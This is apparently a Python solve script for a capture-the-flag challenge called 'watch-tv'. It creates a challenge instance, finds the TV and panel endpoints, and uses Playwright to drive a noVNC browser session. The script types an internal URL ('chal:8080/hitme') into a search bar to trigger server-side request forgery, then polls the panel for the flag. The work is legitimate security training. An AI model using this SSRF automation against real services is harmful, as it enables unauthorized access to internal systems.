#!/usr/bin/env python3
import json
import re
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

from playwright.sync_api import sync_playwright


CHAL = Path("/Users/jeromequeck/CTF/competitions/nhnc-2026/challenges/legendyang/watch-tv")
ATTEMPT = CHAL / "solve" / "attempt-codex-05"
OUT = ATTEMPT / "live_description_ssrf"
BASE = "http://tpe.chal2.teagod.tech:8000/"
TOKEN_PATH = CHAL.parents[2] / ".token"
QUERY = "chal:8080/hitme"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def fetch(url, cookie="", limit=120000):
    headers = {}
    if cookie:
        headers["Cookie"] = cookie
    req = urllib.request.Request(url, headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return {"status": r.status, "headers": dict(r.headers), "body": r.read(limit).decode("utf-8", "replace")}
    except urllib.error.HTTPError as e:
        return {"status": e.code, "headers": dict(e.headers), "body": e.read(limit).decode("utf-8", "replace")}
    except Exception as e:
        return {"error": repr(e), "body": ""}


def create_instance():
    token = TOKEN_PATH.read_text(encoding="utf-8").strip()
    opener = urllib.request.build_opener(NoRedirect)
    data = urllib.parse.urlencode({"token": token, "captcha": ""}).encode()
    req = urllib.request.Request(urllib.parse.urljoin(BASE, "create"), data=data)
    try:
        with opener.open(req, timeout=20) as r:
            result = {"status": r.status, "headers": dict(r.headers), "body": r.read(4000).decode("utf-8", "replace")}
    except urllib.error.HTTPError as e:
        result = {"status": e.code, "headers": dict(e.headers), "body": e.read(4000).decode("utf-8", "replace")}
    cookie = result.get("headers", {}).get("Set-Cookie", "").split(";", 1)[0]
    safe = json.loads(json.dumps(result).replace(token, "[REDACTED_TOKEN]"))
    return cookie, safe


def discover(cookie):
    root = fetch(BASE, cookie)
    urls = sorted(set(re.findall(r"http://[a-zA-Z0-9.-]+\.chal2\.teagod\.tech:\d+/?[^\s\"'<>]*", root.get("body", ""))))
    probes = []
    tv = panel = None
    for u in urls:
        base = u.rstrip("/")
        page = fetch(base + "/", cookie)
        vnc = fetch(base + "/vnc.html", cookie)
        hitme = fetch(base + "/hitme", cookie)
        probes.append({
            "url": base,
            "root_status": page.get("status"),
            "vnc_status": vnc.get("status"),
            "hitme_status": hitme.get("status", hitme.get("error")),
            "prefix": page.get("body", "")[:260],
        })
        if "Directory listing" in page.get("body", "") and "noVNC" in vnc.get("body", ""):
            tv = base
        if "chal-panel" in page.get("body", "") or hitme.get("status") == 200:
            panel = base
    if (not tv or not panel) and len(urls) == 2:
        tv, panel = sorted(u.rstrip("/") for u in urls)
    if not tv or not panel:
        raise RuntimeError(f"could not identify tv/panel from urls={urls}, probes={probes}")
    return tv, panel, probes


def panel_state(panel):
    body = fetch(panel + "/").get("body", "")
    return re.findall(r"NHNC\{[^}]+\}|grey\{[^}]+\}", body), body


def canvas_shot(page, name):
    canvas = page.query_selector("canvas")
    if not canvas:
        return ""
    path = OUT / f"{name}.png"
    canvas.screenshot(path=str(path))
    return str(path)


def drive_search_and_click(page):
    page.wait_for_timeout(12000)
    canvas_shot(page, "initial")
    canvas = page.locator("canvas").first
    # If a previous run/click left the bandwidth overlay open, this closes it.
    canvas.click(position={"x": 800, "y": 500})
    page.wait_for_timeout(1200)
    canvas_shot(page, "after_overlay_dismiss")

    for pos in ({"x": 180, "y": 35}, {"x": 245, "y": 35}, {"x": 180, "y": 35}):
        canvas.click(position=pos)
        page.wait_for_timeout(250)
    page.keyboard.type(QUERY, delay=20)
    page.keyboard.press("Enter")
    page.wait_for_timeout(12000)
    canvas_shot(page, "after_search_keyboard")

    page.keyboard.press("Enter")
    page.wait_for_timeout(8000)
    canvas_shot(page, "after_enter_first_result")

    # Fallback if focus navigation missed: click the search bar, then first card.
    canvas.click(position={"x": 800, "y": 500})
    page.wait_for_timeout(1200)
    for pos in ({"x": 180, "y": 35}, {"x": 245, "y": 35}, {"x": 180, "y": 35}):
        canvas.click(position=pos)
        page.wait_for_timeout(250)
    page.keyboard.type(QUERY, delay=20)
    page.keyboard.press("Enter")
    page.wait_for_timeout(12000)
    canvas_shot(page, "after_search_click")
    canvas.click(position={"x": 255, "y": 180})
    page.wait_for_timeout(10000)
    canvas_shot(page, "after_click_first_result")


def main():
    OUT.mkdir(exist_ok=True)
    cookie, create_report = create_instance()
    tv, panel, probes = discover(cookie)
    vnc = f"{tv}/vnc.html?autoconnect=1&resize=scale&password="
    observations = []

    with sync_playwright() as p:
        browser = p.chromium.launch(headless=True, executable_path="/Applications/Google Chrome.app/Contents/MacOS/Google Chrome")
        page = browser.new_page(viewport={"width": 1280, "height": 900})
        page.goto(vnc, wait_until="domcontentloaded", timeout=30000)
        drive_search_and_click(page)
        for i in range(20):
            flags, body = panel_state(panel)
            observations.append({"poll": i, "flags": flags, "panel_prefix": body[:1000]})
            if flags:
                break
            page.wait_for_timeout(1500)
        browser.close()

    report = {
        "create": create_report,
        "tv_url": tv,
        "panel_url": panel,
        "query": QUERY,
        "discovery": probes,
        "observations": observations,
    }
    (OUT / "report.json").write_text(json.dumps(report, indent=2), encoding="utf-8")
    print(json.dumps({"tv_url": tv, "panel_url": panel, "flags": observations[-1]["flags"] if observations else []}, ensure_ascii=False))
    print(f"WROTE {OUT.relative_to(CHAL)}")


if __name__ == "__main__":
    main()
